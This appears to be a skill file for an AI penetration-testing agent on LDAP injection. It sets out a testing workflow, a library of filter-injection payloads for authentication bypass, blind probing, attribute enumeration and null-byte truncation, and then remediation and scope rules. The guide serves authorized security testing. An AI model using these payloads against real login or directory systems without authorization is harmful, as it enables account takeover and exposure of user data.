---
skill: ldap-injection
name: LDAP Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-90]
tags: [vapt, injection, ldap, directory, ad]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# LDAP Injection

## Purpose
Detect injection into LDAP filters and DNs built from user input — enabling
authentication bypass, directory enumeration, and attribute disclosure
against Active Directory / OpenLDAP / 389 DS.

## When to Use
- Login forms backed by LDAP/AD (corporate SSO, VPN, internal apps).
- Search endpoints querying a directory (`?user=`, `?email=`, `?group=`).
- Error messages mentioning `LDAP`, `Invalid DN`, `javax.naming`,
  `ldap_search`, `OperationsError`.
- Any endpoint whose error reveals distinguished-name syntax.

## Preconditions & Signals
- Verbose LDAP errors.
- Login behaviour changes with `*` input.
- Search results vary when filter metacharacters are injected.

## Agent Workflow
1. **Identify filter usage** — username/password/search parameters.
2. **Baseline** — valid and invalid login responses.
3. **Wildcard probe** — inject `*` into username; look for auth bypass or
   enlarged result set.
4. **Filter break-out** — inject `)(cn=*` and `*)(uid=*))(|(uid=*`.
5. **Auth bypass** — try `admin)(|(password=*))`, `*)(uid=*))(|(uid=*`.
6. **Blind boolean** — use `*)(uid=*)(|(uid=admin))` style predicates.
7. **Enumerate attributes** — `*)(objectClass=*` to list entries.
8. **Null-byte** — append `\00` to truncate filters.
9. **Evidence** — request/response, bypassed login, enumerated entries.

## Payload Library

**Wildcard / auth bypass**
```
*
*)(uid=*))(|(uid=*
admin)(!(&(1=0
admin)(|(password=*))
*)(cn=*))(|(cn=*
*)(|(password=*))
```

**Classic filter break-out**
```
)(cn=*
*)(uid=*))(|(uid=*
*)(|(objectClass=*))
```

**Comment / terminator**
```
admin)(!(&(1=0
admin))%00
```

**Blind boolean**
```
*)(uid=*)(|(uid=admin))
*)(|(userPassword=*))
*)(|(mail=*@example.com))
```

**Attribute enumeration**
```
*)(objectClass=*))
*)(|(cn=*)(sn=*)(mail=*)(telephoneNumber=*))
```

**DN injection**
```
cn=admin,dc=example,dc=com
cn=admin)(|(cn=*),dc=example,dc=com
```

**Null byte truncation**
```
admin\00
admin%00
```

**Encoded variants**
```
%2a                  # *
%28%29               # ()
%29%28cn%3d%2a       # )(cn=*
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Login succeeds with `*` or `admin)(|(password=*))` | LDAP injection confirmed |
| LDAP error text | Injection point confirmed |
| Enlarged result set with `*` | Confirmed |
| Blind boolean oracle | Blind confirmed |
| `Invalid DN` error | DN injection confirmed |

## False Positives
- App escapes filter metacharacters properly.
- WAF blocks payload.
- Login failure is generic (no oracle).
- No LDAP backing (mock auth).

## Tooling
`curl`, `Burp Suite`, `ldapsearch` (for lab validation), custom Python
harness, `interactsh` (if LDAP allows external callbacks — rare).

## Reporting
Endpoint, parameter, payload, auth-bypass evidence, enumerated entries,
impact (auth bypass, directory disclosure, privilege escalation).

## Remediation
- Escape LDAP filter metacharacters: `\`, `*`, `(`, `)`, `\0`.
  - Java: `javax.naming.ldap.Rdn.escapeValue()`
  - .NET: `LdapFilterEncode`
- Use parameterised LDAP queries / `DirContext.search` with proper escaping.
- Validate DN components against an allowlist.
- Disable anonymous binds; enforce least privilege on the bind account.
- Suppress verbose LDAP errors.

## Safety & Rules
- Authorized scope only.
- Do not enumerate real user directories beyond a canary entry.
- Use a test account for auth-bypass proof.
- Rate-limit enumeration; log every request.
- Never attempt password spraying.

## References
- OWASP: "LDAP Injection"
- CWE-90
- PortSwigger: "LDAP injection"